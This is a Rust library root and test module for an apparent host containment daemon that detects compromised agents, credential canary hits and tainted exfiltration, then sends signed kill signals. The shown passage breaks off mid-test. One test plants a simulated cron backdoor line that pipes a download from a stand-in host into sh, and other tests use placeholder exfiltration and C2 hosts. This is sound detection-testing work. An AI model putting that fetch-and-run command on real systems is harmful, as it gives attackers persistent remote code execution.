//! Node-local **BULKHEAD** containment daemon library (`bulkheadd`).
//!
//! Orchestrates all 6 core BULKHEAD crates in an async `tokio` runtime with
//! `#![forbid(unsafe_code)]` and zero-panic library guarantees:
//! - [`BulkheadDaemon`]: loads optional `BuildTrustBundle/v1` DSSE JSON, runs live Linux `/proc`
//!   observation, `SnifferEngine`, 80 MB `CausalGraph` (70% backpressure), `SiemCompressor`,
//!   `ForensicBundleBuilder`, `RamKevProfiler`, and `AuthCohortWatchdog`.
//! - [`uds`]: bounded 64 KiB async Tokio Unix Domain Socket NDJSON bridges for inbound
//!   Ed25519-signed `ContainmentTriggerV1` (`/run/bulkhead/trigger.sock`) and outbound
//!   Ed25519-signed `KillSignalV1` (`/run/caplock/control.sock`).
//! - [`scenarios`]: deterministic 27-Second Cyberpandemic Breakout replay & default KEV catalog.

#![forbid(unsafe_code)]

pub mod config;
pub mod daemon;
pub mod ebpf_bridge;
pub mod error;
pub mod events;
pub mod metrics;
pub mod ocsf_export;
pub mod preflight;
pub mod scenarios;
pub mod uds;

pub use config::{
    load_build_trust_bundle_file, load_build_trust_bundle_str, load_signing_key_from_arg_or_file,
    load_verifying_key_from_arg_or_file, now_unix_ms, now_unix_secs, parse_optional_metrics_addr,
    parse_session_key_hex, parse_signing_key_hex, parse_verifying_key_hex, DaemonConfig,
    DaemonConfigFile, DaemonMode, FrontierVaultConfig, FrontierVaultSection, HelmDaemonSection,
    HelmIpcSection, HelmShieldsSection, HelmTelemetrySection, KsppAlignmentSection,
    LoadedBuildTrustBundle, DEFAULT_MAX_UDS_CONNECTIONS, DEFAULT_NODE_SPIFFE_ID,
    DEFAULT_TARGET_SPIFFE_ID, DEFAULT_UDS_IDLE_TIMEOUT_SECS, DEFAULT_UDS_TIMEOUT_MS,
};
pub use daemon::{
    BulkheadDaemon, ContainmentExecution, DaemonIngestReport, DaemonStatusSnapshot,
    ProcObservationSummary, ReadinessDetailResponse, ReadinessSubsystems, ShadowSimDiffMetrics,
    SubsystemReadiness, MAX_RETAINED_ALERTS, MAX_RETAINED_FENCED_ENTRIES,
    MAX_RETAINED_KILL_SIGNALS,
};
pub use ebpf_bridge::{
    encode_bee_shield_param_abi, encode_bee_watchdog_ctrl_abi, encode_siphash_key_cfg_abi,
    inspect_bpf_dir, inspect_bpf_object_bytes, inspect_bpf_object_file, EbpfAttachmentMode,
    EbpfBridge, EbpfBridgeStatus, VerifiedBpfObject, VerifiedBpfProgramSection, ELF_MACHINE_BPF,
    MAX_BPF_OBJECT_BYTES, MAX_BPF_SECTION_INSNS,
};
pub use error::DaemonError;
pub use events::{
    ContainmentEvent, ContainmentEventKind, ContainmentEventLog, ContainmentEventsResponse,
    CONTAINMENT_EVENT_BROADCAST_CAP, MAX_RETAINED_CONTAINMENT_EVENTS,
};
pub use metrics::{
    bind_metrics_listener, run_metrics_accept_loop, spawn_metrics_server, DaemonMetricsSnapshot,
    MetricsServerHandle, MincutHistogramSnapshot, MincutLatencyHistogram, DEFAULT_EVENTS_LIMIT,
    DEFAULT_METRICS_ADDR, MAX_METRICS_CONNECTIONS, MAX_METRICS_REQUEST_BYTES,
    METRICS_CONN_TIMEOUT_SECS, MINCUT_HISTOGRAM_BOUNDS_US,
};
pub use ocsf_export::{
    dispatch_ocsf_frame, encode_ocsf_wire_payload, parse_ocsf_export_endpoint, OcsfExportStats,
    OcsfExportTarget, OcsfExporter, MAX_OCSF_EXPORT_PAYLOAD_BYTES, OCSF_HTTP_EXPORT_TIMEOUT_MS,
};
pub use preflight::{
    EbpfMode, EbpfPreflightReport, TIER_DEGRADED_LEGACY_FALLBACK, TIER_FULL_EBPF_LSM_ENFORCE,
    TIER_OBSERVE_AND_USERSPACE_READY, TIER_USERSPACE_ONLY,
};
pub use scenarios::{
    build_27s_breakout_graph, build_27s_breakout_records, build_default_kev_catalog,
    build_graph_from_replay_records, build_sample_build_trust_bundle, load_replay_edges_file,
    pack_pid_tgid, parse_op_code, parse_replay_edges_str, BreakoutScenario, ReplayEdgeRecord,
    BREAKOUT_ATTACK_EPOCH,
};
pub use uds::{
    bind_unix_listener, cleanup_socket_file, map_protocol_err_to_ack_code,
    read_ndjson_line_bounded, run_trigger_accept_loop, send_containment_trigger_uds,
    send_kill_signal_uds, spawn_trigger_server, TriggerServerHandle,
};

#[cfg(test)]
mod tests {
    use std::fs;
    use std::sync::Arc;

    use bulkhead_forensics::verify_forensic_bundle;
    use bulkhead_graph::{BackpressureDecision, EdgeEnrichment};
    use bulkhead_kev::{
        BeeStaticPredicateRule, BeeStaticTemplateSpec, TrafficCohort, WatchdogObservation,
        WatchdogVerdict, BEE_TEMPLATE_VERSION_V1,
    };
    use bulkhead_protocol::{
        decode_observed_edges_ndjson, sign_build_trust_bundle, verify_observed_edges_dsse,
        BeeBackend, BeeShadowPolicy, BeeShieldManifest, CausalEdge, CausalEdgeFlags, CausalOpCode,
        ContainmentTriggerReason, ContainmentTriggerV1, KillSignalV1, KillTriggerReason,
        NdjsonCodec, UdsAck, BEE_MANIFEST_SCHEMA_V1, DEFAULT_CONTROL_FRESHNESS_MS,
        MAX_UDS_FRAME_BYTES, TAINT_C_IAM_CREDS, TAINT_C_KMS_KEYS, TAINT_C_PII, TAINT_I_SIGNED,
        TAINT_I_UNTRUSTED,
    };
    use bulkhead_sniffer::{EdgeContext, InferenceObservation, SseChunkObservation};
    use ed25519_dalek::SigningKey;
    use tempfile::TempDir;
    use tokio::io::{AsyncWriteExt, BufReader};
    use tokio::net::UnixStream;
    use tokio::sync::Mutex as AsyncMutex;

    use super::*;

    fn test_key(seed: u8) -> SigningKey {
        SigningKey::from_bytes(&[seed; 32])
    }

    /// Spawn a real async mock `CAPLOCK` control UDS server that collects every received
    /// `KillSignalV1` frame and replies with `UdsAck::ok`.
    async fn spawn_mock_caplock_server(
        sock_path: std::path::PathBuf,
    ) -> (
        Arc<AsyncMutex<Vec<KillSignalV1>>>,
        tokio::sync::watch::Sender<bool>,
        tokio::task::JoinHandle<()>,
    ) {
        let listener = bind_unix_listener(&sock_path).expect("bind mock caplock sock");
        let received = Arc::new(AsyncMutex::new(Vec::new()));
        let received_clone = Arc::clone(&received);
        let (stop_tx, mut stop_rx) = tokio::sync::watch::channel(false);

        let handle = tokio::spawn(async move {
            loop {
                tokio::select! {
                    res = listener.accept() => {
                        let Ok((stream, _)) = res else { break; };
                        let store = Arc::clone(&received_clone);
                        tokio::spawn(async move {
                            let (r, mut w) = stream.into_split();
                            let mut reader = BufReader::new(r);
                            while let Ok(Some(line)) = read_ndjson_line_bounded(&mut reader).await {
                                if let Ok(ks) = NdjsonCodec::decode_frame::<KillSignalV1>(&line) {
                                    let ack = UdsAck::ok(ks.causal_cut_id.clone(), 42);
                                    store.lock().await.push(ks);
                                    if let Ok(frame) = NdjsonCodec::encode_frame(&ack) {
                                        let _ = w.write_all(&frame).await;
                                        let _ = w.flush().await;
                                    }
                                }
                            }
                        });
                    }
                    _ = stop_rx.changed() => {
                        if *stop_rx.borrow() {
                            break;
                        }
                    }
                }
            }
        });

        (received, stop_tx, handle)
    }

    #[test]
    fn daemon_modes_and_key_parsers_work_cleanly() {
        assert_ne!(DaemonMode::Observe, DaemonMode::Enforce);
        assert_eq!(
            "observe".parse::<DaemonMode>().expect("parse"),
            DaemonMode::Observe
        );
        assert_eq!(
            "enforce".parse::<DaemonMode>().expect("parse"),
            DaemonMode::Enforce
        );
        assert!("bogus".parse::<DaemonMode>().is_err());

        let sk = test_key(0x44);
        let seed_hex = hex::encode(sk.to_bytes());
        let pub_hex = hex::encode(sk.verifying_key().as_bytes());
        assert_eq!(
            parse_signing_key_hex(&seed_hex, "test")
                .expect("sk")
                .to_bytes(),
            sk.to_bytes()
        );
        assert_eq!(
            parse_verifying_key_hex(&format!("ed25519:{pub_hex}"), "test")
                .expect("vk")
                .as_bytes(),
            sk.verifying_key().as_bytes()
        );
        assert!(parse_signing_key_hex("not-hex", "test").is_err());
        assert!(parse_verifying_key_hex("abcd", "test").is_err());
    }

    #[tokio::test]
    async fn uds_containment_trigger_roundtrip_verifies_sig_soft_fences_and_rejects_forgeries() {
        let tmp = TempDir::new().expect("tempdir");
        let trigger_sock = tmp.path().join("trigger.sock");
        let caplock_sock = tmp.path().join("caplock.sock");

        let node_sk = test_key(0x44);
        let caplock_sk = test_key(0x55);
        let attacker_sk = test_key(0x99);

        let (caplock_received, caplock_stop, caplock_handle) =
            spawn_mock_caplock_server(caplock_sock.clone()).await;

        let daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Enforce,
            node_spiffe_id: "spiffe://acme.prod/ns/sec/sa/bulkhead-node-07".to_owned(),
            trigger_sock: trigger_sock.clone(),
            caplock_sock: caplock_sock.clone(),
            node_signing_key: node_sk.clone(),
            caplock_verifying_key: Some(caplock_sk.verifying_key()),
            ..DaemonConfig::default()
        })
        .expect("init daemon");

        // Pre-seed a realistic compromised agent + IMDS sink in the daemon's causal graph.
        let bad_epoch = 0x0194_b8f2_7c41_7e20_u64;
        let now_ms = now_unix_ms();
        let fork_edge = CausalEdge {
            ts_ns: now_ms.saturating_mul(1_000_000),
            cgroup_id: 700,
            pid_tgid: pack_pid_tgid(4001),
            parent_pid_tgid: pack_pid_tgid(4000),
            obj_id: 0,
            lineage_epoch: bad_epoch,
            taint_c: 0,
            taint_i: TAINT_I_UNTRUSTED,
            op_code: CausalOpCode::Fork.as_u8(),
            flags: 0,
            lineage_flags: 0xb74b,
            _reserved: [0; 6],
        };
        daemon
            .ingest_causal_edge(
                &fork_edge,
                &EdgeEnrichment {
                    parent_proc_path: Some("/app/triage-agent".to_owned()),
                    proc_path: Some("/bin/sh".to_owned()),
                    matches_baseline: Some(false),
                    ..Default::default()
                },
                None,
            )
            .await
            .expect("ingest fork");

        let server = daemon.spawn_trigger_server().expect("spawn trigger UDS");

        // 1. Valid signed ContainmentTriggerV1 over live AF_UNIX socket -> UdsAck::ok + soft-fence + KillSignalV1!
        let valid_trig = ContainmentTriggerV1::new_signed(
            "spiffe://acme.prod/ns/sec/sa/caplock-proxy-07",
            format!("{bad_epoch:016x}"),
            "spiffe://acme.prod/ns/agents/sa/issue-triage",
            pack_pid_tgid(4000),
            ContainmentTriggerReason::CheatCanaryHit,
            "sha256:9b12c40000000000000000000000000000000000000000000000000000000002",
            now_unix_ms(),
            &caplock_sk,
        )
        .expect("sign trigger");

        let ack = send_containment_trigger_uds(&trigger_sock, &valid_trig, 5_000)
            .await
            .expect("send trigger");
        assert_eq!(ack.status, "ok");
        assert!(ack.error_code.is_none());
        assert!(!ack.ack_id.is_empty());

        let snap = daemon.status_snapshot();
        assert_eq!(snap.triggers_handled, 1);
        assert!(snap.soft_fenced_pids.contains(&4000));
        assert!(snap.soft_fenced_pids.contains(&4001));
        assert!(snap.fenced_epochs.contains(&format!("{bad_epoch:016x}")));

        // Verify mock CAPLOCK control.sock received a cryptographically valid KillSignalV1!
        let received_signals = caplock_received.lock().await;
        assert!(
            !received_signals.is_empty(),
            "expected KillSignalV1 on mock CAPLOCK control.sock"
        );
        received_signals[0]
            .verify(
                &node_sk.verifying_key(),
                Some(now_unix_ms()),
                DEFAULT_CONTROL_FRESHNESS_MS,
            )
            .expect("KillSignalV1 Ed25519 signature valid");
        assert_eq!(
            received_signals[0].epoch_prefix,
            format!("{bad_epoch:016x}")
        );
        assert_eq!(received_signals[0].causal_cut_id, ack.ack_id);
        drop(received_signals);

        // 2. Wrong signing key -> rejected with INVALID_SIG!
        let forged_trig = ContainmentTriggerV1::new_signed(
            "spiffe://acme.prod/ns/sec/sa/caplock-proxy-07",
            format!("{bad_epoch:016x}"),
            "spiffe://acme.prod/ns/agents/sa/issue-triage",
            pack_pid_tgid(4000),
            ContainmentTriggerReason::TaintViolation,
            "sha256:9b12c40000000000000000000000000000000000000000000000000000000002",
            now_unix_ms(),
            &attacker_sk,
        )
        .expect("sign forged");
        let forged_ack = send_containment_trigger_uds(&trigger_sock, &forged_trig, 5_000)
            .await
            .expect("forged ack");
        assert_eq!(forged_ack.status, "error");
        assert_eq!(forged_ack.error_code.as_deref(), Some("INVALID_SIG"));

        // 3. Stale timestamp (>30s old) -> rejected with STALE_TIMESTAMP!
        let stale_trig = ContainmentTriggerV1::new_signed(
            "spiffe://acme.prod/ns/sec/sa/caplock-proxy-07",
            format!("{bad_epoch:016x}"),
            "spiffe://acme.prod/ns/agents/sa/issue-triage",
            pack_pid_tgid(4000),
            ContainmentTriggerReason::ManifestDrift,
            "sha256:9b12c40000000000000000000000000000000000000000000000000000000002",
            now_unix_ms().saturating_sub(120_000),
            &caplock_sk,
        )
        .expect("sign stale");
        let stale_ack = send_containment_trigger_uds(&trigger_sock, &stale_trig, 5_000)
            .await
            .expect("stale ack");
        assert_eq!(stale_ack.status, "error");
        assert_eq!(stale_ack.error_code.as_deref(), Some("STALE_TIMESTAMP"));

        // 4. Oversized >64 KiB frame -> rejected with FRAME_TOO_LARGE without OOM!
        let mut raw_stream = UnixStream::connect(&trigger_sock).await.expect("connect");
        let mut oversized = vec![b'x'; MAX_UDS_FRAME_BYTES + 32];
        oversized.push(b'\n');
        raw_stream.write_all(&oversized).await.expect("write");
        raw_stream.flush().await.expect("flush");
        let mut reader = BufReader::new(raw_stream);
        let resp_line = read_ndjson_line_bounded(&mut reader)
            .await
            .expect("read ack")
            .expect("some ack");
        let oversized_ack: UdsAck = NdjsonCodec::decode_frame(&resp_line).expect("decode ack");
        assert_eq!(oversized_ack.status, "error");
        assert_eq!(oversized_ack.error_code.as_deref(), Some("FRAME_TOO_LARGE"));

        server.shutdown().await;
        let _ = caplock_stop.send(true);
        let _ = caplock_handle.await;
    }

    #[tokio::test]
    async fn uds_outbound_killsignals_fire_on_jit_llm_canary_and_actplane_taint() {
        let tmp = TempDir::new().expect("tempdir");
        let caplock_sock = tmp.path().join("caplock.sock");
        let node_sk = test_key(0x44);

        let (caplock_received, caplock_stop, caplock_handle) =
            spawn_mock_caplock_server(caplock_sock.clone()).await;

        let daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Enforce,
            node_spiffe_id: "spiffe://acme.prod/ns/sec/sa/bulkhead-node-07".to_owned(),
            caplock_sock: caplock_sock.clone(),
            node_signing_key: node_sk.clone(),
            ..DaemonConfig::default()
        })
        .expect("init daemon");

        let now_ms = now_unix_ms();

        // A. HONESTCUE JIT-LLM raw-IP inference + memfd ANON_EXEC chain -> KillTriggerReason::JitLlmExec
        let sse_chunks: Vec<SseChunkObservation> = (0..5u64)
            .map(|i| SseChunkObservation {
                ts_ms: now_ms + i * 40,
                payload: format!(
                    "data: {{\"id\":\"cmpl-1\",\"choices\":[{{\"index\":0,\"delta\":{{\"content\":\"tok{i}\"}}}}]}}"
                ),
            })
            .collect();
        let inf = InferenceObservation {
            ts_ms: now_ms,
            pid_tgid: pack_pid_tgid(7100),
            parent_pid_tgid: pack_pid_tgid(1),
            cgroup_id: 88,
            sock_cookie: 9001,
            proc_path: Some("/tmp/.cache/honestcue".to_owned()),
            elf_build_id: None,
            dst_addr: "203.0.113.55".to_owned(),
            dst_port: 443,
            sni: None,
            dst_asn: Some(13_335),
            http_method: Some("POST".to_owned()),
            http_path: Some("/v1/chat/completions".to_owned()),
            http_headers: vec![("Authorization".to_owned(), "Bearer sk-rogue-123".to_owned())],
            request_body: Some(r#"{"model":"gpt-5","stream":true}"#.to_owned()),
            sse_chunks,
            lineage_epoch: 0x0194_b8f2_7c41_7e20,
            taint_c: 0,
            taint_i: TAINT_I_UNTRUSTED,
        };
        let beacon_alerts = daemon.inspect_inference(&inf).await.expect("inspect inf");
        assert!(!beacon_alerts.is_empty());

        let memfd_edge = CausalEdge {
            ts_ns: (now_ms + 300).saturating_mul(1_000_000),
            cgroup_id: 88,
            pid_tgid: pack_pid_tgid(7100),
            parent_pid_tgid: pack_pid_tgid(1),
            obj_id: 0xBEEF,
            lineage_epoch: 0x0194_b8f2_7c41_7e20,
            taint_c: 0,
            taint_i: TAINT_I_UNTRUSTED,
            op_code: CausalOpCode::Memfd.as_u8(),
            flags: CausalEdgeFlags::ANON_EXEC.bits(),
            lineage_flags: 0,
            _reserved: [0; 6],
        };
        let jit_report = daemon
            .ingest_causal_edge(
                &memfd_edge,
                &EdgeEnrichment {
                    proc_path: Some("/tmp/.cache/honestcue".to_owned()),
                    sink_uri: Some("memfd:jit_stage2".to_owned()),
                    ..Default::default()
                },
                Some(&EdgeContext {
                    proc_path: Some("/tmp/.cache/honestcue".to_owned()),
                    target_uri: Some("memfd:jit_stage2".to_owned()),
                    ..Default::default()
                }),
            )
            .await
            .expect("ingest memfd");
        assert!(jit_report.delivered_kill_signals >= 1);

        // B. Passive CHeaT kernel canary op -> KillTriggerReason::CheatCanary
        let canary_edge = CausalEdge {
            ts_ns: (now_ms + 400).saturating_mul(1_000_000),
            cgroup_id: 89,
            pid_tgid: pack_pid_tgid(7200),
            parent_pid_tgid: pack_pid_tgid(1),
            obj_id: 0xCAFE,
            lineage_epoch: 0x1111_2222_3333_4444,
            taint_c: 0,
            taint_i: TAINT_I_UNTRUSTED,
            op_code: CausalOpCode::Canary.as_u8(),
            flags: 0,
            lineage_flags: 0,
            _reserved: [0; 6],
        };
        let canary_report = daemon
            .ingest_causal_edge(
                &canary_edge,
                &EdgeEnrichment {
                    proc_path: Some("/tmp/recon".to_owned()),
                    sink_uri: Some("/etc/bulkhead/decoys/aws_credentials".to_owned()),
                    ..Default::default()
                },
                Some(&EdgeContext {
                    proc_path: Some("/tmp/recon".to_owned()),
                    target_uri: Some("/etc/bulkhead/decoys/aws_credentials".to_owned()),
                    ..Default::default()
                }),
            )
            .await
            .expect("ingest canary");
        assert!(canary_report.delivered_kill_signals >= 1);

        // C. ActPlane Hard Context Split taint exfiltration -> KillTriggerReason::ActplaneTaintExfil
        let taint_edge = CausalEdge {
            ts_ns: (now_ms + 500).saturating_mul(1_000_000),
            cgroup_id: 90,
            pid_tgid: pack_pid_tgid(7300),
            parent_pid_tgid: pack_pid_tgid(1),
            obj_id: 0xDEAD,
            lineage_epoch: 0x5555_6666_7777_8888,
            taint_c: TAINT_C_IAM_CREDS | TAINT_C_KMS_KEYS,
            taint_i: TAINT_I_UNTRUSTED,
            op_code: CausalOpCode::Connect.as_u8(),
            flags: 0,
            lineage_flags: 0,
            _reserved: [0; 6],
        };
        let taint_report = daemon
            .ingest_causal_edge(
                &taint_edge,
                &EdgeEnrichment {
                    proc_path: Some("/app/worker".to_owned()),
                    sink_uri: Some("tls://evil-c2.invalid:443".to_owned()),
                    is_protected_sink: true,
                    ..Default::default()
                },
                Some(&EdgeContext {
                    proc_path: Some("/app/worker".to_owned()),
                    target_uri: Some("tls://evil-c2.invalid:443".to_owned()),
                    ..Default::default()
                }),
            )
            .await
            .expect("ingest taint");
        assert!(taint_report.delivered_kill_signals >= 1);

        // Verify ALL 3 distinct KillTriggerReasons arrived over live Unix socket & passed Ed25519!
        let received = caplock_received.lock().await;
        assert!(received.len() >= 3);
        for ks in received.iter() {
            ks.verify(
                &node_sk.verifying_key(),
                Some(now_unix_ms()),
                DEFAULT_CONTROL_FRESHNESS_MS,
            )
            .expect("every received KillSignalV1 verifies");
        }
        assert!(received
            .iter()
            .any(|k| k.trigger_reason == KillTriggerReason::JitLlmExec));
        assert!(received
            .iter()
            .any(|k| k.trigger_reason == KillTriggerReason::CheatCanary));
        assert!(received
            .iter()
            .any(|k| k.trigger_reason == KillTriggerReason::ActplaneTaintExfil));

        let _ = caplock_stop.send(true);
        let _ = caplock_handle.await;
    }

    #[tokio::test]
    async fn daemon_orchestrates_bundle_proc_ram_kev_siem_watchdog_and_eu_cra_forensics() {
        let tmp = TempDir::new().expect("tempdir");
        let ironforge_sk = test_key(0x33);
        let node_sk = test_key(0x44);

        // 1. Write a real DSSE-signed BuildTrustBundle/v1 JSON to disk.
        let bundle_stmt = build_sample_build_trust_bundle();
        let dsse = sign_build_trust_bundle(&bundle_stmt, &ironforge_sk).expect("sign bundle");
        let bundle_path = tmp.path().join("build_trust_bundle.dsse.json");
        fs::write(
            &bundle_path,
            serde_json::to_vec_pretty(&dsse).expect("json"),
        )
        .expect("write");

        // Wrong Ironforge pubkey MUST fail closed!
        let wrong_vk = test_key(0xAA).verifying_key();
        assert!(BulkheadDaemon::new(DaemonConfig {
            bundle_path: Some(bundle_path.clone()),
            ironforge_verifying_key: Some(wrong_vk),
            ..DaemonConfig::default()
        })
        .is_err());

        // Create a hermetic clean rootfs for persistence hunting so tests never scan host /etc.
        let rootfs = tmp.path().join("rootfs");
        fs::create_dir_all(rootfs.join("etc/cron.d")).expect("mkdir");
        fs::write(rootfs.join("etc/crontab"), b"SHELL=/bin/sh\n").expect("write");

        let daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Observe,
            node_spiffe_id: "spiffe://acme.prod/ns/sec/sa/bulkhead-node-07".to_owned(),
            bundle_path: Some(bundle_path),
            ironforge_verifying_key: Some(ironforge_sk.verifying_key()),
            node_signing_key: node_sk.clone(),
            rootfs_root: rootfs.clone(),
            bee_shields_enabled: true,
            ..DaemonConfig::default()
        })
        .expect("init daemon with verified bundle");

        let baseline = daemon.capture_persistence_baseline().expect("baseline");
        assert!(!baseline.entries.is_empty());

        // Plant a simulated post-compromise cron backdoor.
        fs::write(
            rootfs.join("etc/cron.d/backdoor"),
            b"* * * * * root curl http://evil.invalid/stage | sh\n",
        )
        .expect("write backdoor");

        // 2. Live Linux /proc/self observation & RAM-KEV audit.
        let proc_summary = daemon.observe_live_proc_once(Some(16)).expect("proc obs");
        assert!(proc_summary.pids_discovered > 0);
        let ram_kev_report = daemon.run_ram_kev_audit(None).expect("ram-kev self");
        assert_eq!(ram_kev_report.processes_scanned, 1);
        assert!(ram_kev_report.mapped_elf_objects > 0);

        // 3. Stream repetitive baseline edges + anomalous edge -> >70% SIEM compression & ObservedEdgeV1 export!
        let now_ms = now_unix_ms();
        for i in 0..120u64 {
            let e = CausalEdge {
                ts_ns: (now_ms + i).saturating_mul(1_000_000),
                cgroup_id: 10,
                pid_tgid: pack_pid_tgid(300),
                parent_pid_tgid: pack_pid_tgid(1),
                obj_id: i % 3,
                lineage_epoch: 0,
                taint_c: 0,
                taint_i: TAINT_I_SIGNED,
                op_code: CausalOpCode::Tls.as_u8(),
                flags: 0,
                lineage_flags: 0,
                _reserved: [0; 6],
            };
            daemon
                .ingest_causal_edge(
                    &e,
                    &EdgeEnrichment {
                        proc_path: Some("/app/payments-api".to_owned()),
                        sink_uri: Some("tls://postgres-ledger:5432".to_owned()),
                        elf_build_id: Some("4e9a11223344556677889900aabbccddeeff00f1".to_owned()),
                        matches_baseline: Some(true),
                        ..Default::default()
                    },
                    None,
                )
                .await
                .expect("baseline edge");
        }
        let anom = CausalEdge {
            ts_ns: (now_ms + 500).saturating_mul(1_000_000),
            cgroup_id: 99,
            pid_tgid: pack_pid_tgid(900),
            parent_pid_tgid: pack_pid_tgid(1),
            obj_id: 7777,
            lineage_epoch: BREAKOUT_ATTACK_EPOCH,
            taint_c: TAINT_C_PII,
            taint_i: TAINT_I_UNTRUSTED,
            op_code: CausalOpCode::Connect.as_u8(),
            flags: 0,
            lineage_flags: 0,
            _reserved: [0; 6],
        };
        daemon
            .ingest_causal_edge(
                &anom,
                &EdgeEnrichment {
                    proc_path: Some("/tmp/rogue".to_owned()),
                    sink_uri: Some("tls://exfil.invalid:443".to_owned()),
                    is_protected_sink: true,
                    matches_baseline: Some(false),
                    ..Default::default()
                },
                None,
            )
            .await
            .expect("anom edge");

        let (sg, metrics) = daemon.flush_siem_subgraph().expect("flush siem");
        sg.verify(&node_sk.verifying_key())
            .expect("verify subgraph");
        assert!(
            metrics.event_reduction_ratio > 0.70,
            "expected >70% SIEM compression, got {}",
            metrics.event_reduction_ratio
        );

        // ObservedEdgeV1 NDJSON & DSSE export for IRONFORGE!
        let ndjson = daemon.export_observed_edges_ndjson(true).expect("ndjson");
        let parsed = decode_observed_edges_ndjson(&ndjson).expect("decode");
        assert_eq!(parsed.len(), 1);
        assert_eq!(parsed[0].sink_uri, "tls://exfil.invalid:443");
        let obs_dsse = daemon.export_observed_edges_dsse(true).expect("dsse");
        let verified_obs =
            verify_observed_edges_dsse(&obs_dsse, &node_sk.verifying_key()).expect("verify dsse");
        assert_eq!(verified_obs.predicate.observed_edges.len(), 1);

        // 4. Register .bee AuthCohortWatchdog -> RT-5 unauth flood ignored -> genuine auth regression detaches!
        let spec = BeeStaticTemplateSpec {
            template_version: BEE_TEMPLATE_VERSION_V1.to_owned(),
            is_static_template: true,
            rules: vec![BeeStaticPredicateRule::PayloadMaxLen {
                symbol: "SSL_do_handshake".to_owned(),
                max_bytes: 4096,
            }],
        };
        let mut bee = BeeShieldManifest {
            schema: BEE_MANIFEST_SCHEMA_V1.to_owned(),
            shield_id: "bee-cve-2026-41022-v1".to_owned(),
            cve_id: "CVE-2026-41022".to_owned(),
            kev_catalog_entry: true,
            disclosure_date: "2026-12-18".to_owned(),
            target_purl: "pkg:deb/debian/openssl@3.0.11".to_owned(),
            target_symbols: vec!["SSL_do_handshake".to_owned()],
            target_elf_build_ids: vec![],
            enforcement_backend: BeeBackend::EbpfLsm,
            artifact_path: "shield.template.json".to_owned(),
            artifact_blake3: spec.blake3_digest().expect("digest"),
            predicate_summary: "Bound TLS ClientHello".to_owned(),
            expected_deny_status_codes: vec![400, 403],
            shadow_gate_policy: BeeShadowPolicy {
                min_auth_cohort_samples: 100,
                max_benign_divergence_pct: 0.0,
                max_cpu_overhead_pct: 5.0,
                watchdog_detach_ms: 10,
            },
            issued_at: now_unix_secs().saturating_sub(60),
            expires_at: now_unix_secs() + 14 * 86_400 - 60,
            ttl_days: 14,
            publisher_id: "https://shields.bulkhead.dev/kev-feed".to_owned(),
            sig: String::new(),
        };
        bee.sign(&node_sk).expect("sign bee");
        daemon.register_bee_watchdog(&bee, 1).expect("register wd");

        let unauth_v = daemon
            .record_watchdog_observation(
                &bee.shield_id,
                &WatchdogObservation {
                    cohort: TrafficCohort::Unauthenticated,
                    status_code: 500,
                    latency_us: 999_999,
                    blocked_by_shield: false,
                    timestamp_ms: now_ms,
                },
            )
            .expect("unauth obs");
        assert_eq!(unauth_v, WatchdogVerdict::IgnoredUnauthenticated);

        // 5. Capture signed EU CRA <24h .tar.gz forensic bundle & cryptographically verify!
        let bundle_tar = tmp.path().join("eu_cra_incident.tar.gz");
        let built = daemon
            .capture_forensic_bundle(
                &bundle_tar,
                "Daemon Incident Capture",
                "Captured live /proc + cron persistence drift",
                &[],
                true,
            )
            .expect("capture bundle");
        assert!(built.eu_cra_bundle.within_24h_sla);
        let verified_forensics =
            verify_forensic_bundle(&bundle_tar, &node_sk.verifying_key()).expect("verify tar.gz");
        assert!(verified_forensics.eu_cra_bundle.within_24h_sla);
        assert!(verified_forensics.verified_entry_count >= 6);
        let p_report = verified_forensics
            .persistence_report
            .expect("persistence report");
        assert!(p_report
            .findings
            .iter()
            .any(|f| f.relative_path == "/etc/cron.d/backdoor"));

        // 6. Verify 70% backpressure throttles noisy cgroup while pinning critical EXEC!
        daemon.set_ringbuf_fill_pct(78);
        let mut throttled = 0usize;
        for i in 0..80u64 {
            let noisy = CausalEdge {
                ts_ns: (now_ms + 1_000).saturating_mul(1_000_000) + i * 1_000,
                cgroup_id: 999,
                pid_tgid: pack_pid_tgid(5555),
                parent_pid_tgid: pack_pid_tgid(5550),
                obj_id: i,
                lineage_epoch: 0,
                taint_c: 0,
                taint_i: TAINT_I_SIGNED,
                op_code: CausalOpCode::Open.as_u8(),
                flags: 0,
                lineage_flags: 0,
                _reserved: [0; 6],
            };
            let rep = daemon
                .ingest_causal_edge(&noisy, &EdgeEnrichment::default(), None)
                .await
                .expect("noisy open");
            if rep.backpressure.is_throttled() {
                throttled += 1;
            }
        }
        assert!(throttled > 0, "expected 70% backpressure throttling");

        let pinned_exec = CausalEdge {
            ts_ns: (now_ms + 2_000).saturating_mul(1_000_000),
            cgroup_id: 999,
            pid_tgid: pack_pid_tgid(5556),
            parent_pid_tgid: pack_pid_tgid(5555),
            obj_id: 0,
            lineage_epoch: BREAKOUT_ATTACK_EPOCH,
            taint_c: 0,
            taint_i: TAINT_I_UNTRUSTED,
            op_code: CausalOpCode::Exec.as_u8(),
            flags: 0,
            lineage_flags: 0,
            _reserved: [0; 6],
        };
        let pinned_rep = daemon
            .ingest_causal_edge(&pinned_exec, &EdgeEnrichment::default(), None)
            .await
            .expect("pinned exec");
        assert_eq!(
            pinned_rep.backpressure,
            BackpressureDecision::AcceptPinnedAncestor
        );

        let status = daemon.status_snapshot();
        assert!(status.bundle_signature_verified);
        assert!(status.bundle_digest.is_some());
    }

    #[test]
    fn helm_configmap_toml_sectioned_and_flat_formats_parse_and_validate() {
        let helm_rendered = r#"
[daemon]
mode = "enforce"
shadow_sim = true
ram_kev = true
max_blast_pct = 1.0
ringbuf_backpressure_pct = 70
arena_max_mb = 80

[ipc]
trigger_socket = "/run/bulkhead/custom-trigger.sock"
caplock_control_socket = "/run/caplock/custom-control.sock"

[shields]
post_disclosure_bee_enabled = false
max_ttl_days = 14
require_auth_cohort_shadow = true
auth_cohort_watchdog_ms = 10

[telemetry]
ocsf_export_endpoint = "https://siem.example/ocsf"
siem_compression_enabled = true
"#;
        let cfg = DaemonConfig::from_toml_str(helm_rendered).expect("helm toml parses");
        assert_eq!(cfg.mode, DaemonMode::Enforce);
        assert!(cfg.shadow_sim);
        assert!(cfg.ram_kev);
        assert!((cfg.max_collateral_ratio - 0.01).abs() < 1e-9);
        assert_eq!(cfg.ringbuf_backpressure_pct, 70);
        assert_eq!(cfg.arena_max_mb, 80);
        assert_eq!(
            cfg.trigger_sock,
